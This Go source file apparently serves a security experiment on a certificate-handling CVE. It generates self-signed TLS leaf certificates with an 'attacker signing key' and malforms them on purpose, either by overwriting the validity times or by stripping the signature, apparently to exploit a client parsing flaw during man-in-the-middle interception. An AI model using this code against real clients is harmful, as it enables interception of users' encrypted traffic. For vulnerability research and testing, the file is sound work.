// Package boringfail constructs malformed leaf certificates for the
// CVE-2026-114015 experiment.
package boringfail

import (
	"bytes"
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/asn1"
	"errors"
	"fmt"
	"math/big"
	"net"
	"strings"
	"time"
)

// Mode selects how a valid leaf certificate is malformed.
type Mode string

const (
	// ModeValidity corrupts the validity time fields in TBSCertificate.
	// This is the form used by mitmproxy PR #8731 (--boringfail).
	ModeValidity Mode = "validity"
	// ModeTBSOnly keeps only the TBSCertificate inside the outer SEQUENCE,
	// dropping signatureAlgorithm and signatureValue (MitmCat / fake.go).
	ModeTBSOnly Mode = "tbs-only"
)

func ParseMode(value string) (Mode, error) {
	switch strings.ToLower(strings.TrimSpace(value)) {
	case "", string(ModeValidity):
		return ModeValidity, nil
	case string(ModeTBSOnly):
		return ModeTBSOnly, nil
	default:
		return "", fmt.Errorf("unsupported boringfail mode %q", value)
	}
}

func (m Mode) Valid() bool {
	return m == ModeValidity || m == ModeTBSOnly
}

func (m Mode) String() string { return string(m) }

// GenerateKey creates a fresh attacker signing key.
func GenerateKey() (*ecdsa.PrivateKey, error) {
	return ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
}

// BuildMalformedLeaf creates a self-signed server leaf for host and applies
// mode. The returned leaf template is the parsed certificate before
// malformation and can be used by callers for host/key checks.
func BuildMalformedLeaf(host string, key *ecdsa.PrivateKey, mode Mode) ([]byte, *x509.Certificate, error) {
	if host == "" {
		return nil, nil, errors.New("empty host name")
	}
	if key == nil {
		return nil, nil, errors.New("nil attacker key")
	}
	resolved, err := ParseMode(string(mode))
	if err != nil {
		return nil, nil, err
	}
	serial, err := rand.Int(rand.Reader, new(big.Int).Lsh(big.NewInt(1), 128))
	if err != nil {
		return nil, nil, err
	}
	serial.Add(serial, big.NewInt(1))
	commonName := host
	if len(commonName) > 64 {
		commonName = commonName[:64]
	}
	now := time.Now()
	tmpl := &x509.Certificate{
		SerialNumber:          serial,
		Subject:               pkix.Name{CommonName: commonName},
		NotBefore:             now.Add(-24 * time.Hour),
		NotAfter:              now.Add(365 * 24 * time.Hour),
		KeyUsage:              x509.KeyUsageDigitalSignature,
		ExtKeyUsage:           []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth},
		BasicConstraintsValid: true,
	}
	if ip := net.ParseIP(host); ip != nil {
		tmpl.IPAddresses = []net.IP{ip}
	} else {
		tmpl.DNSNames = []string{host}
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, tmpl, &key.PublicKey, key)
	if err != nil {
		return nil, nil, err
	}
	leaf, err := x509.ParseCertificate(der)
	if err != nil {
		return nil, nil, err
	}
	malformed, err := MalformedLeaf(der, resolved)
	if err != nil {
		return nil, nil, err
	}
	return malformed, leaf, nil
}

// MalformedLeaf converts a valid certificate DER to the selected malformed form.
func MalformedLeaf(certDER []byte, mode Mode) ([]byte, error) {
	resolved, err := ParseMode(string(mode))
	if err != nil {
		return nil, err
	}
	switch resolved {
	case ModeValidity:
		return CorruptValidityTimes(certDER)
	case ModeTBSOnly:
		return TBSCertificateOnly(certDER)
	default:
		return nil, fmt.Errorf("unsupported boringfail mode %q", mode)
	}
}

// CorruptValidityTimes replaces the two UTCTime/GeneralizedTime contents in
// the certificate's validity field with 'X'. The DER remains structurally
// parseable by minimal SPKI parsers, while strict X.509 parsers reject it.
// This is the form live-tested by mitmproxy PR #8731; corrupting the time
// bytes also keeps the outer SEQUENCE loadable by OpenSSL's chain loader.
func CorruptValidityTimes(der []byte) ([]byte, error) {
	d := bytes.Clone(der)
	readTLV := func(off int) (derTLV, error) {
		if off+2 > len(d) {
			return derTLV{}, errors.New("truncated DER TLV")
		}
		tag := d[off]
		p := off + 1
		length := int(d[p])
		p++
		if length&0x80 != 0 {
			n := length & 0x7f
			if n == 0 || n > 4 || p+n > len(d) {
				return derTLV{}, errors.New("unsupported DER length")
			}
			length = 0
			for i := range n {
				length = length<<8 | int(d[p+i])
			}
			p += n
		}
		if p+length > len(d) {
			return derTLV{}, errors.New("DER TLV exceeds buffer")
		}
		return derTLV{tag: tag, content: p, length: length}, nil
	}
	children := func(start, end int) ([]derTLV, error) {
		if start > end || end > len(d) {
			return nil, errors.New("DER children out of bounds")
		}
		var out []derTLV
		for p := start; p < end; {
			item, err := readTLV(p)
			if err != nil {
				return nil, err
			}
			out = append(out, item)
			p = item.content + item.length
		}
		if len(out) > 0 {
			last := out[len(out)-1]
			if last.content+last.length != end {
				return nil, errors.New("DER children do not align with parent length")
			}
		} else if start != end {
			return nil, errors.New("DER children do not align with parent length")
		}
		return out, nil
	}

	outer, err := readTLV(0)
	if err != nil {
		return nil, err
	}
	if outer.tag != 0x30 || outer.content+outer.length != len(d) {
		return nil, errors.New("certificate is not a DER SEQUENCE")
	}
	top, err := children(outer.content, outer.content+outer.length)
	if err != nil {
		return nil, err
	}
	if len(top) == 0 || top[0].tag != 0x30 {
		return nil, errors.New("missing TBSCertificate")
	}
	tbs := top[0]
	kids, err := children(tbs.content, tbs.content+tbs.length)
	if err != nil {
		return nil, err
	}
	idx := 0
	if len(kids) > 0 && kids[0].tag == 0xA0 {
		idx = 1
	}
	if len(kids) <= idx+3 {
		return nil, errors.New("TBSCertificate has no validity field")
	}
	validity := kids[idx+3]
	if validity.tag != 0x30 {
		return nil, errors.New("validity is not a SEQUENCE")
	}
	times, err := children(validity.content, validity.content+validity.length)
	if err != nil {
		return nil, err
	}
	if len(times) < 2 {
		return nil, errors.New("validity has fewer than two times")
	}
	for _, item := range times[:2] {
		if item.tag != 0x17 && item.tag != 0x18 {
			return nil, fmt.Errorf("unexpected time tag 0x%02x", item.tag)
		}
		if item.length == 0 {
			return nil, errors.New("zero-length time")
		}
		for i := range item.length {
			d[item.content+i] = 'X'
		}
	}
	return d, nil
}

// TBSCertificateOnly keeps only the TBSCertificate inside the outer SEQUENCE,
// dropping signatureAlgorithm and signatureValue (the form used by MitmCat and
// the original fake.go).
func TBSCertificateOnly(certDER []byte) ([]byte, error) {
	var outer asn1.RawValue
	rest, err := asn1.Unmarshal(certDER, &outer)
	if err != nil {
		return nil, err
	}
	if len(rest) != 0 || outer.Class != 0 || outer.Tag != 16 || !outer.IsCompound {
		return nil, errors.New("unexpected certificate DER")
	}
	var tbs asn1.RawValue
	if _, err := asn1.Unmarshal(outer.Bytes, &tbs); err != nil {
		return nil, err
	}
	if tbs.Class != 0 || tbs.Tag != 16 || !tbs.IsCompound {
		return nil, errors.New("first certificate field is not TBSCertificate")
	}
	out := []byte{0x30}
	out = append(out, derLength(len(tbs.FullBytes))...)
	out = append(out, tbs.FullBytes...)
	return out, nil
}

func derLength(n int) []byte {
	if n < 0x80 {
		return []byte{byte(n)}
	}
	var raw []byte
	for x := n; x > 0; x >>= 8 {
		raw = append([]byte{byte(x)}, raw...)
	}
	return append([]byte{byte(0x80 | len(raw))}, raw...)
}

type derTLV struct {
	tag     byte
	content int
	length  int
}
